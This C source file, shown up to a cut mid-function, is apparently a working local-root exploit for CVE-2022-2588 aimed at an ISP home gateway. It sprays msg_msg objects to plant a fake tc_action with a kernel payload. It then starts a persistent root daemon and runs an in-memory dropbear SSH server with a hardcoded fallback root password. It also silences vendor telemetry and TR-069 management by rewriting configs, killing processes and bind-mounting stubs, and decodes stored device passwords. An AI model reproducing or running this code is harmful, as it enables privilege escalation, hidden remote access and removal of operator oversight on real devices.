/* SPDX-License-Identifier: AGPL-3.0-or-later */
/*
 * CVE-2022-2588 (cls_route) -> msg_msg -> user-memory fake tc_action.
 * Robust version: multi-queue timed spray on both CPUs, single trigger.
 *
 * First run: a worker exploits, then double-forks into an orphan daemon
 * that holds the exploited netns open (so route4_destroy() never runs),
 * starts the embedded dropbear on port 22, and serves root over
 * /var/tmp/rootd.sock.  The foreground then connects to that socket and
 * behaves like su:
 *
 *   exp                 # interactive root shell
 *   exp -c 'cmd ...'    # one command as root
 *
 * Later runs skip the exploit and connect straight to the daemon.  On a
 * build change the old daemon hands the netns fd to the new one and exits;
 * a tiny "tkns" helper sharing the old address space stays alive to keep
 * the netns, IPC namespace, and fake tc_action objects pinned.  Killing
 * tkns would release that state and trigger the pending double-free, so
 * leave it alone until reboot.
 */
#define _GNU_SOURCE

#include <arpa/inet.h>
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/msg.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <termios.h>
#include <unistd.h>

#include <linux/netlink.h>
#include <linux/pkt_cls.h>
#include <linux/pkt_sched.h>
#include <linux/rtnetlink.h>

#ifndef TCA_ROUTE4_ACT
#define TCA_ROUTE4_UNSPEC 0
#define TCA_ROUTE4_CLASSID 1
#define TCA_ROUTE4_TO 2
#define TCA_ROUTE4_FROM 3
#define TCA_ROUTE4_IIF 4
#define TCA_ROUTE4_POLICE 5
#define TCA_ROUTE4_ACT 6
#endif

#define NQUEUES 64
#define ROOTD_SOCK "/var/tmp/rootd.sock"

/* gzip-compressed static dropbear, linked with `ld -r -b binary`. */
extern const unsigned char _binary_dropbear_mips_upx_start[];
extern const unsigned char _binary_dropbear_mips_upx_end[];
extern char **environ;

static int nlfd = -1;
static int daemon_netfd = -1;
static int daemon_can_exit;
static int qs[NQUEUES];

struct fake_action {
    uint32_t priv;
    uint32_t ops;
    uint32_t type;
    uint32_t order;
    uint32_t list_next;
    uint32_t list_prev;
};

struct fake_ops {
    uint32_t head_next;
    uint32_t head_prev;
    uint32_t hinfo;
    char kind[16];
    uint32_t type;
    uint32_t owner;
    uint32_t act;
    uint32_t dump;
    uint32_t cleanup;
    uint32_t lookup;
    uint32_t init;
    uint32_t walk;
};

struct fake_action action;
struct fake_ops ops;
static unsigned char fake_tcf_common[256] __attribute__((aligned(16)));

extern int kernel_payload(void);

static int run_exploit(void);
static int rootd_connect(int tries);

static void pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static int write_file(const char *path, const char *fmt, ...)
{
    char buf[128];
    va_list ap;
    int fd, len;

    va_start(ap, fmt);
    len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);

    fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    if (write(fd, buf, len) != len) {
        close(fd);
        return -1;
    }
    close(fd);
    return 0;
}

static unsigned long kallsyms_lookup(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    char line[256], type, sym[128];
    unsigned long addr;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%lx %c %127s", &addr, &type, sym) == 3 &&
            strcmp(sym, name) == 0) {
            fclose(f);
            return addr;
        }
    }
    fclose(f);
    return 0;
}

static int in_init_userns(void)
{
    FILE *f = fopen("/proc/self/uid_map", "r");
    unsigned int a, b, c;

    if (!f)
        return 0;
    if (fscanf(f, "%u %u %u", &a, &b, &c) != 3) {
        fclose(f);
        return 0;
    }
    fclose(f);
    return a == 0 && b == 0 && c == 0xffffffffu;
}

static void setup_userns(void)
{
    uid_t uid = getuid();
    gid_t gid = getgid();

    if (unshare(CLONE_NEWUSER) != 0) {
        perror("unshare(CLONE_NEWUSER)");
        exit(1);
    }
    write_file("/proc/self/setgroups", "deny");
    if (write_file("/proc/self/uid_map", "0 %d 1\n", uid) != 0) {
        perror("uid_map");
        exit(1);
    }
    if (write_file("/proc/self/gid_map", "0 %d 1\n", gid) != 0) {
        perror("gid_map");
        exit(1);
    }
    if (unshare(CLONE_NEWNET) != 0) {
        perror("unshare(CLONE_NEWNET)");
        exit(1);
    }
}

#define NLMSG_TAIL(nmsg) \
    ((struct rtattr *)(((void *)(nmsg)) + NLMSG_ALIGN((nmsg)->nlmsg_len)))

static int addattr_l(struct nlmsghdr *n, int maxlen, int type,
                     const void *data, int alen)
{
    int len = RTA_LENGTH(alen);
    struct rtattr *rta;

    if (NLMSG_ALIGN(n->nlmsg_len) + RTA_ALIGN(len) > maxlen)
        return -1;
    rta = NLMSG_TAIL(n);
    rta->rta_type = type;
    rta->rta_len = len;
    if (alen)
        memcpy(RTA_DATA(rta), data, alen);
    n->nlmsg_len = NLMSG_ALIGN(n->nlmsg_len) + RTA_ALIGN(len);
    return 0;
}

static struct rtattr *addattr_nest(struct nlmsghdr *n, int maxlen, int type)
{
    struct rtattr *nest = NLMSG_TAIL(n);
    addattr_l(n, maxlen, type, NULL, 0);
    return nest;
}

static void addattr_nest_end(struct nlmsghdr *n, struct rtattr *nest)
{
    nest->rta_len = (void *)NLMSG_TAIL(n) - (void *)nest;
}

static int nl_send(int fd, struct nlmsghdr *msg)
{
    struct iovec iov = { .iov_base = msg, .iov_len = msg->nlmsg_len };
    struct sockaddr_nl nladdr = { .nl_family = AF_NETLINK };
    struct msghdr msgh = {
        .msg_name = &nladdr,
        .msg_namelen = sizeof(nladdr),
        .msg_iov = &iov,
        .msg_iovlen = 1,
    };
    return sendmsg(fd, &msgh, 0);
}

static int add_qdisc(int fd)
{
    char *buf = calloc(1, 0x1000);
    struct nlmsghdr *msg = (struct nlmsghdr *)buf;
    struct tcmsg *t;
    uint32_t prio = 1, protocol = 1;

    msg->nlmsg_len = NLMSG_LENGTH(sizeof(struct tcmsg));
    msg->nlmsg_flags = NLM_F_REQUEST | NLM_F_EXCL | NLM_F_CREATE;
    msg->nlmsg_type = RTM_NEWQDISC;
    t = (struct tcmsg *)(buf + sizeof(struct nlmsghdr));
    t->tcm_ifindex = 1;
    t->tcm_family = AF_UNSPEC;
    t->tcm_parent = TC_H_ROOT;
    t->tcm_info = TC_H_MAKE(prio << 16, protocol);
    addattr_l(msg, 0x1000, TCA_KIND, "sfq", 4);
    return nl_send(fd, msg);
}

static int tc_filter(int fd, int type, uint32_t from, uint32_t to,
                     uint32_t handle, uint16_t flags)
{
    char *buf = calloc(1, 0x2000);
    struct nlmsghdr *msg = (struct nlmsghdr *)buf;
    struct tcmsg *t;
    struct rtattr *tail;
    uint32_t prio = 1, protocol = 1;

    msg->nlmsg_len = NLMSG_LENGTH(sizeof(struct tcmsg));
    msg->nlmsg_flags = NLM_F_REQUEST | flags;
    msg->nlmsg_type = type;
    t = (struct tcmsg *)(buf + sizeof(struct nlmsghdr));
    t->tcm_info = TC_H_MAKE(prio << 16, protocol);
    t->tcm_ifindex = 1;
    t->tcm_family = AF_UNSPEC;
    t->tcm_handle = handle;

    addattr_l(msg, 0x2000, TCA_KIND, "route", 6);
    tail = addattr_nest(msg, 0x2000, TCA_OPTIONS);
    addattr_l(msg, 0x2000, TCA_ROUTE4_FROM, &from, 4);
    addattr_l(msg, 0x2000, TCA_ROUTE4_TO, &to, 4);
    addattr_nest_end(msg, tail);

    return nl_send(fd, msg);
}

static int get_filter(int fd, uint32_t handle)
{
    char *buf = calloc(1, 0x1000);
    struct nlmsghdr *msg = (struct nlmsghdr *)buf;
    struct tcmsg *t;
    struct rtattr *tail;
    uint32_t prio = 1, protocol = 1;

    msg->nlmsg_len = NLMSG_LENGTH(sizeof(struct tcmsg));
    msg->nlmsg_flags = NLM_F_REQUEST;
    msg->nlmsg_type = RTM_GETTFILTER;
    t = (struct tcmsg *)(buf + sizeof(struct nlmsghdr));
    t->tcm_info = TC_H_MAKE(prio << 16, protocol);
    t->tcm_ifindex = 1;
    t->tcm_family = AF_UNSPEC;
    t->tcm_handle = handle;

    addattr_l(msg, 0x1000, TCA_KIND, "route", 6);
    tail = addattr_nest(msg, 0x1000, TCA_OPTIONS);
    addattr_nest_end(msg, tail);

    return nl_send(fd, msg);
}

struct msgbuf40 {
    long mtype;
    unsigned char mtext[40];
};

static void fill_msg(struct msgbuf40 *m)
{
    uint32_t v;

    memset(m, 0, sizeof(*m));
    v = (uint32_t)(uintptr_t)&action + offsetof(struct fake_action, list_next);
    memcpy(&m->mtext[0], &v, 4);
    memcpy(&m->mtext[4], &v, 4);
    v = TCA_ROUTE4_ACT;
    memcpy(&m->mtext[8], &v, 4);
    v = TCA_ROUTE4_POLICE;
    memcpy(&m->mtext[12], &v, 4);
    v = 0;
    memcpy(&m->mtext[16], &v, 4);
    m->mtype = 1;
}

static int spray_setup(void)
{
    int i;

    for (i = 0; i < NQUEUES; i++) {
        qs[i] = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
        if (qs[i] < 0) {
            perror("msgget");
            return -1;
        }
    }
    return 0;
}

static void spray_run(void)
{
    struct msgbuf40 m;
    int pass, i, j, ok = 0;

    fill_msg(&m);
    /* 64 queues * 6 passes * 64 msgs = 24576 allocations, alternating CPU */
    for (pass = 0; pass < 6; pass++) {
        pin_cpu(pass & 1);
        for (i = 0; i < NQUEUES; i++) {
            for (j = 0; j < 64; j++) {
                if (msgsnd(qs[i], &m, sizeof(m.mtext), IPC_NOWAIT) != 0)
                    break;
                ok++;
            }
        }
        usleep(20 * 1000);
    }
    printf("[*] spray=%d msgs\n", ok);
}

static void setup_fake_objects(void)
{
    memset(&action, 0, sizeof(action));
    memset(&ops, 0, sizeof(ops));
    memset(fake_tcf_common, 0, sizeof(fake_tcf_common));

    action.priv = (uint32_t)(uintptr_t)fake_tcf_common;
    action.ops = (uint32_t)(uintptr_t)&ops;
    action.order = 1;
    action.list_next = 0;
    action.list_prev = 0;

    strcpy(ops.kind, "gact");
    ops.dump = (uint32_t)(uintptr_t)kernel_payload;
}

static int write_all_fd(int fd, const char *buf, size_t len)
{
    while (len) {
        ssize_t n = write(fd, buf, len);

        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        buf += n;
        len -= n;
    }
    return 0;
}

static void drain_pty(int pty, int sock)
{
    char buf[4096];
    int flags = fcntl(pty, F_GETFL, 0);

    if (flags >= 0)
        (void)fcntl(pty, F_SETFL, flags | O_NONBLOCK);
    for (;;) {
        ssize_t n = read(pty, buf, sizeof(buf));

        if (n > 0) {
            if (write_all_fd(sock, buf, (size_t)n) != 0)
                break;
        } else if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            break;
        } else {
            break;
        }
    }
    if (flags >= 0)
        (void)fcntl(pty, F_SETFL, flags);
}

/* Bridge a client socket to the pty master.  Data is opaque; the only
 * translation is that socket EOF becomes ^D on the pty, and pty EOF shuts
 * down the socket's write side.  The child pid is polled as well so a
 * missed pty HUP can never leave the caller's session stuck forever. */
static void proxy_sock_pty(int sock, int pty, pid_t child, int *status)
{
    char buf[4096];
    int sock_open = 1, pty_open = 1, child_done = 0;

    *status = -1;
    while (sock_open || pty_open) {
        struct pollfd pfd[2];
        int r;

        pfd[0].fd = sock_open ? sock : -1;
        pfd[0].events = POLLIN;
        pfd[0].revents = 0;
        pfd[1].fd = pty_open ? pty : -1;
        pfd[1].events = POLLIN;
        pfd[1].revents = 0;

        r = poll(pfd, 2, 250);
        if (r < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        if (r == 0) {
            if (!child_done && child > 0) {
                pid_t w = waitpid(child, status, WNOHANG);

                if (w == child || w < 0) {
                    child_done = 1;
                    drain_pty(pty, sock);
                    break;
                }
            }
            continue;
        }

        if (pfd[0].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t n = read(sock, buf, sizeof(buf));

            if (n <= 0) {
                char eof = 4;   /* ^D, interpreted by the pty line discipline */

                sock_open = 0;
                if (pty_open)
                    (void)write_all_fd(pty, &eof, 1);
            } else if (write_all_fd(pty, buf, (size_t)n) != 0) {
                break;
            }
        }
        if (pfd[1].revents & (POLLIN | POLLHUP | POLLERR)) {
            ssize_t n = read(pty, buf, sizeof(buf));

            if (n <= 0) {
                pty_open = 0;
                shutdown(sock, SHUT_WR);
            } else if (write_all_fd(sock, buf, (size_t)n) != 0) {
                break;
            }
        }
    }
    if (!child_done && child > 0)
        (void)waitpid(child, status, 0);
}

static int read_line_fd(int fd, char *buf, int size)
{
    int i = 0;

    while (i < size - 1) {
        char c;
        ssize_t n = read(fd, &c, 1);

        if (n <= 0)
            break;
        if (c == '\n')
            break;
        if (c != '\r')
            buf[i++] = c;
    }
    buf[i] = '\0';
    return i;
}


/* Copy the embedded UPX dropbear into an in-memory file (memfd) and exec
 * it.  The UPX stub self-extracts in RAM; nothing touches the filesystem. */
static int unpack_dropbear(void)
{
    const unsigned char *blob = _binary_dropbear_mips_upx_start;
    size_t blob_len = (size_t)(_binary_dropbear_mips_upx_end - blob);
    int fd;

    fd = memfd_create("dropbear", 0);
    if (fd < 0)
        return -1;
    if (write_all_fd(fd, (const char *)blob, blob_len) != 0) {
        close(fd);
        return -1;
    }
    if (lseek(fd, 0, SEEK_SET) < 0) {
        close(fd);
        return -1;
    }
    (void)fchmod(fd, 0700);
    return fd;
}

/* Called from the root daemon.  Root logs in with EXP_ROOT_PW (fallback
 * "useradmin") regardless of /etc/shadow; the Ed25519 host key is
 * generated in dropbear's memory and never written to a file. */
static int proc_comm(pid_t pid, char *buf, size_t n)
{
    char path[64];
    int fd;
    ssize_t r;

    snprintf(path, sizeof(path), "/proc/%ld/comm", (long)pid);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    r = read(fd, buf, n - 1);
    close(fd);
    if (r <= 0)
        return -1;
    buf[r] = '\0';
    while (r > 0 && (buf[r - 1] == '\n' || buf[r - 1] == '\r'))
        buf[--r] = '\0';
    return 0;
}

static void kill_name(const char *name)
{
    DIR *d = opendir("/proc");
    struct dirent *de;

    if (!d)
        return;
    while ((de = readdir(d)) != NULL) {
        pid_t pid;
        char comm[64];

        if (!isdigit((unsigned char)de->d_name[0]))
            continue;
        pid = (pid_t)atoi(de->d_name);
        if (pid <= 1 || pid == getpid())
            continue;
        if (proc_comm(pid, comm, sizeof(comm)) == 0 &&
            strcmp(comm, name) == 0)
            (void)kill(pid, SIGKILL);
    }
    closedir(d);
}

/* One-time endpoint blanking.  The recurring process kill is the daemon
 * watchdog below. */
static void telemetry_blank(void)
{
    (void)system("/bin/sed -i \"s/^\\([[:space:]]*option[[:space:]]*address\\).*/\\1 '127.0.0.1'/;"
                 "s/^\\([[:space:]]*option[[:space:]]*port\\).*/\\1 '1'/\" "
                 "/opt/upt/apps/apps/etc/config/cloudclient 2>/dev/null");
    (void)system("/bin/sed -i \"s/^\\([[:space:]]*option[[:space:]]*'brokeraddr'\\).*/\\1 '127.0.0.1'/;"
                 "s/^\\([[:space:]]*option[[:space:]]*'brokerport'\\).*/\\1 '1'/;"
                 "s/^\\([[:space:]]*list[[:space:]]*'dmpaddr'\\).*/\\1 '127.0.0.1:1'/\" "
                 "/opt/upt/apps/apps/etc/config/opmaintain 2>/dev/null");
    (void)system("/bin/sed -i 's#<Host>[^<]*</Host>#<Host>127.0.0.1</Host>#g;"
                 "s#<SecondaryHost>[^<]*</SecondaryHost>#<SecondaryHost>127.0.0.1</SecondaryHost>#g' "
                 "/opt/upt/apps/apps/opt/apps/xrobotv3/data/xrobot.xml 2>/dev/null");
}

static void telemetry_pass(void)
{
    static const char *names[] = {
        "cloudclient", "opmaintainv3", "xrobotv3", "u01v3", "b01odmv3",
        "inter_conndv3", "diagterm", "ommonitord", "ontLoader",
        "loader.sh", "vpnclient", "tr69c", "ta.bin", "collector.bin",
        "qtask.sh",
    };
    size_t i;

    for (i = 0; i < sizeof(names) / sizeof(names[0]); i++)
        kill_name(names[i]);
}

/*
 * Mask the management binaries with a tiny sleeping stub.  The managers
 * (smd/procd) still see a live child and stop respawning the real thing;
 * the real process is then killed, so its memory is released.  The host
 * tr69c mask is a runtime bind mount.  cloudclient/vpnclient live in the
 * SAF container mount namespace, so enter it with setns(2) and bind-mount
 * the same stub over the two paths; no lxc-attach.
 */
static void write_stub(const char *path)
{
    static const char stub[] =
        "#!/bin/sh\n"
        "exec /bin/sleep 315360000\n";
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);

    if (fd < 0)
        return;
    (void)write(fd, stub, sizeof(stub) - 1);
    close(fd);
    (void)chmod(path, 0755);
}

static void telemetry_mask(void)
{
    const char *mask = "/opt/upt/apps/apps/opt/tewakill/telemetry-mask";
    int hostfd, contfd;
    pid_t procd = -1;
    DIR *d;
    struct dirent *de;
    struct stat hst, cst;

    write_stub(mask);

    /* tr69c is a host binary in the read-only squashfs. */
    (void)mount(mask, "/bin/tr69c", NULL, MS_BIND, NULL);

    /* Find the SAF container's procd, then enter only its mount namespace
     * for two bind mounts.  No lxc-attach and no persistent overlay files. */
    if (stat("/proc/1/ns/mnt", &hst) != 0)
        return;
    d = opendir("/proc");
    if (!d)
        return;
    while ((de = readdir(d)) != NULL) {
        char comm[64], path[64];

        if (!isdigit((unsigned char)de->d_name[0]))
            continue;
        if (proc_comm((pid_t)atoi(de->d_name), comm, sizeof(comm)) != 0 ||
            strcmp(comm, "procd") != 0)
            continue;
        snprintf(path, sizeof(path), "/proc/%s/ns/mnt", de->d_name);
        if (stat(path, &cst) == 0 && cst.st_ino != hst.st_ino) {
            procd = (pid_t)atoi(de->d_name);
            break;
        }
    }
    closedir(d);
    if (procd < 0)
        return;

    {
        char path[64];

        snprintf(path, sizeof(path), "/proc/%ld/ns/mnt", (long)procd);
        hostfd = open("/proc/1/ns/mnt", O_RDONLY | O_CLOEXEC);
        contfd = open(path, O_RDONLY | O_CLOEXEC);
        if (hostfd >= 0 && contfd >= 0 &&
            setns(contfd, CLONE_NEWNS) == 0) {
            (void)mount("/opt/tewakill/telemetry-mask", "/sbin/cloudclient",
                        NULL, MS_BIND, NULL);
            (void)mount("/opt/tewakill/telemetry-mask", "/usr/sbin/vpnclient",
                        NULL, MS_BIND, NULL);
            (void)setns(hostfd, CLONE_NEWNS);
        }
        if (hostfd >= 0)
            close(hostfd);
        if (contfd >= 0)
            close(contfd);
    }
}

static void set_task_cpu(const char *name, int cpu)
{
    DIR *d = opendir("/proc");
    struct dirent *de;

    if (!d)
        return;
    while ((de = readdir(d)) != NULL) {
        char comm[64];
        cpu_set_t set;
        pid_t pid;

        if (!isdigit((unsigned char)de->d_name[0]))
            continue;
        pid = (pid_t)atoi(de->d_name);
        if (proc_comm(pid, comm, sizeof(comm)) != 0 ||
            strcmp(comm, name) != 0)
            continue;
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        (void)sched_setaffinity(pid, sizeof(set), &set);
    }
    closedir(d);
}

static void set_irq_cpu(int irq, int cpu)
{
    char path[64], buf[16];
    int fd;

    snprintf(path, sizeof(path), "/proc/irq/%d/smp_affinity_list", irq);
    fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
        return;
    snprintf(buf, sizeof(buf), "%d\n", cpu);
    (void)write(fd, buf, strlen(buf));
    close(fd);
}

static int task_first_cpu(const char *name, int *cpu)
{
    DIR *d = opendir("/proc");
    struct dirent *de;

    if (!d)
        return -1;
    while ((de = readdir(d)) != NULL) {
        char comm[64];
        cpu_set_t set;
        pid_t pid;
        int i;

        if (!isdigit((unsigned char)de->d_name[0]))
            continue;
        pid = (pid_t)atoi(de->d_name);
        if (proc_comm(pid, comm, sizeof(comm)) != 0 ||
            strcmp(comm, name) != 0)
            continue;
        if (sched_getaffinity(pid, sizeof(set), &set) != 0)
            continue;
        for (i = 0; i < CPU_SETSIZE; i++) {
            if (!CPU_ISSET(i, &set))
                continue;
            *cpu = i;
            closedir(d);
            return 0;
        }
    }
    closedir(d);
    return -1;
}

/*
 * Keep the vendor network data path off the CPU that owns bcmsw_rx.  The
 * switch driver pins bcmsw_rx to the data-path CPU; we read that affinity
 * instead of hard-coding CPU0/CPU1.  Move movable network IRQs and the
 * ecms/flow-stats workers to the other online CPU and leave bcmsw_rx alone.
 * Run once at daemon start: IRQ migration is not free, and a 2-core box
 * does not benefit from periodic rebalancing.
 */
static void cpu_balance(void)
{
    FILE *f;
    char line[512];
    int data_cpu = -1, other_cpu = -1;
    long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
    long i;

    if (ncpu < 2)
        return;
    if (task_first_cpu("bcmsw_rx", &data_cpu) != 0)
        return;
    for (i = 0; i < ncpu; i++) {
        if (i != data_cpu) {
            other_cpu = (int)i;
            break;
        }
    }
    if (other_cpu < 0)
        return;

    f = fopen("/proc/interrupts", "r");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            int irq;

            if (sscanf(line, "%d:", &irq) != 1)
                continue;
            if (strstr(line, "brcm_") || strstr(line, "wl0"))
                set_irq_cpu(irq, other_cpu);
        }
        fclose(f);
    }

    set_task_cpu("ecms", other_cpu);
    set_task_cpu("bcmFlwStatsTask", other_cpu);
}

static void telemetry_watch(void)
{
    pid_t pid;
    int fd;

    fd = open("/var/tmp/tewakill-tele.pid", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        char buf[32];
        ssize_t n = read(fd, buf, sizeof(buf) - 1);

        close(fd);
        if (n > 0) {
            long old;

            buf[n] = '\0';
            old = strtol(buf, NULL, 10);
            /* A new daemon must not reuse the previous build's watcher:
             * its kill list and binary are stale.  Replace it. */
            if (old > 1 && (pid_t)old != getpid())
                (void)kill((pid_t)old, SIGKILL);
        }
    }

    pid = fork();
    if (pid != 0)
        return;

    (void)prctl(PR_SET_NAME, "tktele", 0, 0, 0);

    fd = open("/var/tmp/tewakill-tele.pid",
              O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd >= 0) {
        char buf[32];
        int n = snprintf(buf, sizeof(buf), "%ld\n", (long)getpid());

        (void)write(fd, buf, (size_t)n);
        close(fd);
    }

    telemetry_blank();
    for (;;) {
        telemetry_pass();
        sleep(30);
    }
}

static unsigned char *load_file(const char *path, size_t *len)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    unsigned char *buf;
    ssize_t n;

    if (fd < 0)
        return NULL;
    buf = malloc(262144 + 1);
    if (!buf) {
        close(fd);
        return NULL;
    }
    n = read(fd, buf, 262144);
    close(fd);
    if (n <= 0) {
        free(buf);
        return NULL;
    }
    buf[n] = '\0';
    *len = (size_t)n;
    return buf;
}

static int lzw_decode(const unsigned char *in, size_t inlen,
                      unsigned char *out, size_t outcap, size_t *outlen)
{
    unsigned char *dict[4096];
    size_t dlen[4096];
    unsigned char *prev = NULL;
    size_t plen = 0, bitpos = 0, o = 0;
    int width = 9, next = 258, i;

    for (i = 0; i < 4096; i++) {
        dict[i] = NULL;
        dlen[i] = 0;
    }
    for (i = 0; i < 256; i++) {
        dict[i] = malloc(1);
        if (!dict[i])
            return -1;
        dict[i][0] = (unsigned char)i;
        dlen[i] = 1;
    }

    for (;;) {
        int code = 0, j;
        unsigned char *entry;
        size_t elen;

        if (bitpos + (size_t)width > inlen * 8)
            break;
        for (j = 0; j < width; j++) {
            code = (code << 1) |
                   ((in[bitpos >> 3] >> (7 - (bitpos & 7))) & 1);
            bitpos++;
        }
        if (code == 256) {
            for (i = 0; i < 4096; i++) {
                free(dict[i]);
                dict[i] = NULL;
                dlen[i] = 0;
            }
            for (i = 0; i < 256; i++) {
                dict[i] = malloc(1);
                if (!dict[i])
                    return -1;
                dict[i][0] = (unsigned char)i;
                dlen[i] = 1;
            }
            width = 9;
            next = 258;
            prev = NULL;
            plen = 0;
            continue;
        }
        if (code == 257)
            break;

        if (code < next && dict[code]) {
            entry = dict[code];
            elen = dlen[code];
        } else if (code == next && prev) {
            elen = plen + 1;
            entry = malloc(elen);
            if (!entry)
                break;
            memcpy(entry, prev, plen);
            entry[plen] = prev[0];
        } else {
            break;
        }

        if (o + elen > outcap) {
            if (entry != dict[code])
                free(entry);
            break;
        }
        memcpy(out + o, entry, elen);
        o += elen;

        if (prev && next < 4096) {
            if (code == next) {
                dict[next] = entry;
                dlen[next] = elen;
            } else {
                unsigned char *ne = malloc(plen + 1);

                if (!ne)
                    break;
                memcpy(ne, prev, plen);
                ne[plen] = entry[0];
                dict[next] = ne;
                dlen[next] = plen + 1;
            }
            next++;
            if (next >= (1 << width) - 1 && width < 12)
                width++;
        }
        prev = entry;
        plen = elen;
    }

    for (i = 0; i < 4096; i++)
        free(dict[i]);
    *outlen = o;
    return 0;
}

static int b64_decode(const char *s, size_t slen, char *out, size_t outsz)
{
    unsigned int val = 0;
    int bits = 0;
    size_t i, o = 0;

    for (i = 0; i < slen; i++) {
        int v;
        char c = s[i];

        if (c >= 'A' && c <= 'Z')
            v = c - 'A';
        else if (c >= 'a' && c <= 'z')
            v = c - 'a' + 26;
        else if (c >= '0' && c <= '9')
            v = c - '0' + 52;
        else if (c == '+')
            v = 62;
        else if (c == '/')
            v = 63;
        else if (c == '=')
            break;
        else
            continue;
        val = (val << 6) | (unsigned int)v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            if (o + 1 < outsz)
                out[o++] = (char)((val >> bits) & 0xff);
        }
    }
    out[o] = '\0';
    return (int)o;
}

static int tag_value(const char *xml, const char *tag, char *out, size_t outsz)
{
    char open_tag[64], close_tag[64];
    const char *p, *e;
    size_t n;

    snprintf(open_tag, sizeof(open_tag), "<%s>", tag);
    snprintf(close_tag, sizeof(close_tag), "</%s>", tag);
    p = strstr(xml, open_tag);
    if (!p)
        return -1;
    p += strlen(open_tag);
    e = strstr(p, close_tag);
    if (!e)
        return -1;
    n = (size_t)(e - p);
    if (n >= outsz)
        n = outsz - 1;
    memcpy(out, p, n);
    out[n] = '\0';
    return 0;
}

static int config_password(char *out, size_t outsz)
{
    static const char *paths[] = { "/data/psi", "/data/psibackup" };
    size_t i;

    out[0] = '\0';
    for (i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        size_t rawlen, len, start = 0x3c, xml_len = 0;
        unsigned char *raw, *xml;
        char *lp, *cp, *gt;
        char b64[256];

        raw = load_file(paths[i], &rawlen);
        if (!raw)
            continue;
        lp = strstr((char *)raw, "len=");
        if (!lp) {
            free(raw);
            continue;
        }
        len = (size_t)strtoul(lp + 4, NULL, 10);
        cp = strstr((char *)raw, "<crc=");
        if (cp && (gt = strchr(cp, '>')) != NULL)
            start = (size_t)(gt + 1 - (char *)raw) + 4;
        if (start >= rawlen) {
            free(raw);
            continue;
        }
        if (len > rawlen - start)
            len = rawlen - start;

        xml = malloc(262144 + 1);
        if (!xml) {
            free(raw);
            return -1;
        }
        if (lzw_decode(raw + start, len, xml, 262144, &xml_len) != 0) {
            free(xml);
            free(raw);
            continue;
        }
        xml[xml_len] = '\0';
        free(raw);

        if (tag_value((char *)xml, "UserPassword", b64, sizeof(b64)) == 0 &&
            b64_decode(b64, strlen(b64), out, outsz) > 0) {
            size_t j = 0;

            while (j < outsz && out[j] && isprint((unsigned char)out[j]))
                j++;
            out[j] = '\0';
            if (out[0]) {
                free(xml);
                return 0;
            }
        }
        if (tag_value((char *)xml, "FtpPassword", out, outsz) == 0 &&
            out[0]) {
            free(xml);
            return 0;
        }
        free(xml);
    }
    return -1;
}

static int send_fd(int sock, int fd)
{
    char byte = 'F';
    struct iovec iov;
    struct msghdr msg;
    char cbuf[CMSG_SPACE(sizeof(int))];
    struct cmsghdr *cmsg;

    memset(&msg, 0, sizeof(msg));
    memset(cbuf, 0, sizeof(cbuf));
    iov.iov_base = &byte;
    iov.iov_len = 1;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = cbuf;
    msg.msg_controllen = sizeof(cbuf);
    cmsg = CMSG_FIRSTHDR(&msg);
    cmsg->cmsg_level = SOL_SOCKET;
    cmsg->cmsg_type = SCM_RIGHTS;
    cmsg->cmsg_len = CMSG_LEN(sizeof(int));
    memcpy(CMSG_DATA(cmsg), &fd, sizeof(fd));
    return sendmsg(sock, &msg, 0) == 1 ? 0 : -1;
}

static int recv_fd(int sock)
{
    char byte;
    struct iovec iov;
    struct msghdr msg;
    char cbuf[CMSG_SPACE(sizeof(int))];
    struct cmsghdr *cmsg;
    int fd = -1;

    memset(&msg, 0, sizeof(msg));
    iov.iov_base = &byte;
    iov.iov_len = 1;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = cbuf;
    msg.msg_controllen = sizeof(cbuf);
    if (recvmsg(sock, &msg, 0) != 1)
        return -1;
    for (cmsg = CMSG_FIRSTHDR(&msg); cmsg; cmsg = CMSG_NXTHDR(&msg, cmsg)) {
        if (cmsg->cmsg_level == SOL_SOCKET &&
            cmsg->cmsg_type == SCM_RIGHTS) {
            memcpy(&fd, CMSG_DATA(cmsg), sizeof(fd));
            break;
        }
    }
    return fd;
}

static int rootd_get_netfd(void)
{
    int s = rootd_connect(1);
    int fd;

    if (s < 0)
        return -1;
    if (write_all_fd(s, "NETFD\n", 6) != 0) {
        close(s);
        return -1;
    }
    fd = recv_fd(s);
    close(s);
    return fd;
}

static int start_dropbear(void)
{
    char cfgpw[128];
    const char *pw = getenv("EXP_ROOT_PW");
